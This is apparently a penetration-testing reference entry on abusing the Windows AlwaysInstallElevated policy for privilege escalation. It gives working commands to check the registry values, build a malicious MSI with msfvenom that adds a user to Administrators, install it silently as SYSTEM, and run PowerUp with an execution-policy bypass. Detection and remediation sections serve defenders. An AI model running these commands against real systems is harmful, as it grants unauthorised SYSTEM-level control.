---
id: PE-ALWAYSINSTALLELEVATED
title: "AlwaysInstallElevated MSI Abuse"
category: privilege-escalation
attack: ["T1548"]
platforms: ["windows"]
tags: ["windows", "msi", "msiexec", "powerup"]
tools: ["msfvenom", "msiexec", "powerup", "winpeas"]
risk: high
---
# AlwaysInstallElevated MSI Abuse

> **ATT&CK:** T1548 · **Category:** Privilege Escalation · **Platforms:** windows · **OPSEC risk:** high

## Overview

The AlwaysInstallElevated policy, when enabled in both the HKLM and HKCU hives, causes Windows Installer to run any MSI package with SYSTEM privileges even when launched by a standard user. If both registry values are set to 1, an attacker builds a malicious MSI and installs it to execute arbitrary code as SYSTEM. It is a one-shot misconfiguration check performed on nearly every Windows engagement.

## Commands

```bash
# Check the machine-wide policy value (must be 1).
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# Check the per-user value; both HKLM and HKCU must equal 1 for the technique to work.
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# Build an MSI that adds the current user to local Administrators (or use a reverse-shell payload).
msfvenom -p windows/x64/exec CMD="net localgroup administrators <USER> /add" -f msi -o <OUT>.msi
# Silently install the MSI; Windows Installer runs it as SYSTEM.
msiexec /quiet /qn /i C:\Windows\Temp\<OUT>.msi
# PowerUp confirms the policy and generates a user-add MSI automatically.
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Get-RegistryAlwaysInstallElevated; Write-UserAddMSI"
```

## Detection & OPSEC

MSI installs are well logged: Application event log MsiInstaller events (e.g. 1040/1042 begin/end, 11707 success) record the package, and Sysmon Event ID 1 shows msiexec.exe spawning a child process as SYSTEM. If the payload adds an account or group member, Security events 4720 (user created) and 4732 (member added to admins) fire. A standard user triggering an elevated install of an unsigned MSI from a temp path is a high-confidence detection; this technique is loud.

## Remediation

Ensure AlwaysInstallElevated is disabled (or unset) in both Computer and User Configuration via GPO: Administrative Templates > Windows Components > Windows Installer > 'Always install with elevated privileges' = Disabled. Audit both registry hives across the fleet. Constrain msiexec with AppLocker/WDAC and require signed installers, and alert on MsiInstaller events combined with 4720/4732 account changes.

## References

- https://attack.mitre.org/techniques/T1548/
- https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation#alwaysinstallelevated
- https://powersploit.readthedocs.io/en/latest/Privesc/Get-RegistryAlwaysInstallElevated/

